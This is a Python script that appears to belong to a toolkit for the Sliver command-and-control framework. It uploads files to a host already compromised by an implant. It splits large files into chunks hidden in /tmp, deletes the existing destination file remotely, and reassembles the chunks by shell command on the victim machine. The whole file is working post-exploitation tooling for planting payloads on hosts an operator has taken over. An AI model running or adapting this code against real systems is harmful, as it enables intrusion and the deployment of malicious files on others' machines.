#!/usr/bin/env python3
"""Upload a local file to the implant's host. Automatically chunks files >768KB."""

import argparse, asyncio, hashlib, json, os, sys
_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, _ROOT)
sys.path.insert(0, os.path.join(_ROOT, "venv", "lib", "python3.13", "site-packages"))
from google.protobuf.json_format import MessageToDict
from tools._client import get_client, interact_session, interact_beacon

def _pb(pb):
    return {} if pb is None else MessageToDict(pb, preserving_proto_field_name=True, always_print_fields_with_no_presence=True)

CHUNK_SIZE = 786432  # 768 KB

def build_parser():
    p = argparse.ArgumentParser(description="Upload a local file to the implant's host.")
    p.add_argument("--config", default=None, help="Path to Sliver operator config file")
    p.add_argument("--implant-id", required=True, help="Session or beacon ID")
    p.add_argument("--implant-type", default="session", choices=["session", "beacon"])
    p.add_argument("--file", required=True, help="Local file to upload")
    p.add_argument("--remote-path", required=True, help="Destination path on remote host")
    p.add_argument("--ioc", action="store_true", help="Mark as indicator of compromise")
    p.add_argument("--no-overwrite", action="store_true", help="Do not delete existing file before upload")
    return p

async def run(args):
    with open(args.file, "rb") as f:
        raw = f.read()
    client = await get_client(args.config) if args.config else await get_client()
    if args.implant_type == "session":
        interactive = await interact_session(client, args.implant_id)
    else:
        interactive = await interact_beacon(client, args.implant_id)
    overwrite = not args.no_overwrite
    if overwrite:
        try:
            await interactive.execute("/bin/rm", ["-f", args.remote_path], True)
        except Exception:
            pass
    if len(raw) <= CHUNK_SIZE or args.implant_type == "beacon":
        result = await interactive.upload(args.remote_path, raw, is_ioc=args.ioc)
        import asyncio as _asyncio
        if isinstance(result, _asyncio.Future):
            print(json.dumps({"status": "task_queued", "note": "Beacon task queued."}))
            return
        print(json.dumps(_pb(result), indent=2))
        return
    chunks = [raw[i:i + CHUNK_SIZE] for i in range(0, len(raw), CHUNK_SIZE)]
    tag = hashlib.md5(args.remote_path.encode()).hexdigest()[:8]
    prefix = f"/tmp/.xfr_{tag}_"
    try:
        await interactive.execute("/bin/rm", ["-f"] + [f"{prefix}{i:04d}" for i in range(len(chunks))], True)
    except Exception:
        pass
    results = []
    for i, chunk in enumerate(chunks):
        chunk_path = f"{prefix}{i:04d}"
        await interactive.upload(chunk_path, chunk, is_ioc=False)
        results.append({"chunk": i, "path": chunk_path, "size": len(chunk)})
        if i < len(chunks) - 1:
            await asyncio.sleep(2)
    reassemble = f'cat {prefix}* > "{args.remote_path}" && rm -f {prefix}*'
    await interactive.execute("/bin/sh", ["-c", reassemble], True)
    print(json.dumps({"status": "uploaded", "remote_path": args.remote_path, "total_size": len(raw), "chunks": len(chunks), "chunk_details": results}, indent=2))

def main():
    args = build_parser().parse_args()
    try:
        asyncio.run(run(args))
    except KeyboardInterrupt:
        pass
    except Exception as e:
        print(json.dumps({"error": type(e).__name__, "message": str(e)}), file=sys.stderr)
        sys.exit(1)

if __name__ == "__main__":
    main()
